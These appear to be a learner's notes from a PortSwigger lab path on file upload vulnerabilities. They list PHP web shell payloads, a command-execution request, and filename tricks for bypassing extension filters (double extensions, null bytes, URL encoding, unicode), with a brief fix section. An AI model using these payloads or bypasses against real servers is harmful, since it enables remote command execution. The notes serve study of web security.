# FILE UPLOAD VULNERABILITIES

- **Link:** https://portswigger.net/web-security/learning-paths/file-upload-vulnerabilities/what-are-file-upload-vulnerabilities/file-upload/what-are-file-upload-vulnerabilities
- **Topic:** File Upload Vulnerabilities
- **Level:** Practitioner

<!-- Swap your lab's address for YOUR-LAB-ID.web-security-academy.net -->

## The goal

To complete the learning path

## Exploiting it

```http
`<?php echo file_get_contents('/path/to/target/file'); ?>`
`<?php echo system($_GET['command']); ?>`
`GET /example/exploit.php?command=id HTTP/1.1`

- Provide multiple extensions. Depending on the algorithm used to parse the filename, the following file may be interpreted as either a PHP file or JPG image: `exploit.php.jpg`
- Add trailing characters. Some components will strip or ignore trailing whitespaces, dots, and suchlike: `exploit.php.`
- Try using the URL encoding (or double URL encoding) for dots, forward slashes, and backward slashes. If the value isn't decoded when validating the file extension, but is later decoded server-side, this can also allow you to upload malicious files that would otherwise be blocked: `exploit%2Ephp`
- Add semicolons or URL-encoded null byte characters before the file extension. If validation is written in a high-level language like PHP or Java, but the server processes the file using lower-level functions in C/C++, for example, this can cause discrepancies in what is treated as the end of the filename: `exploit.asp;.jpg` or `exploit.asp%00.jpg`
- Try using multibyte unicode characters, which may be converted to null bytes and dots after unicode conversion or normalization. Sequences like `xC0 x2E`, `xC4 xAE` or `xC0 xAE` may be translated to `x2E` if the filename parsed as a UTF-8 string, but then converted to ASCII characters before being used in a path.
  
  exploit.p.phphp
  
  Polyglots learnt toooooooo

```

## How to fix it
While it's clearly better to prevent dangerous file types being uploaded in the first place, the second line of defense is to stop the server from executing any scripts that do slip through the net.

As a precaution, servers generally only run scripts whose MIME type they have been explicitly configured to execute. Otherwise, they may just return some kind of error message or, in some cases, serve the contents of the file as plain text instead:

`GET /static/exploit.php?command=id HTTP/1.1 Host: normal-website.com HTTP/1.1 200 OK Content-Type: text/plain Content-Length: 39 <?php echo system($_GET['command']); ?>`



## What I learned

Learned various new file upload vulnerability tactics
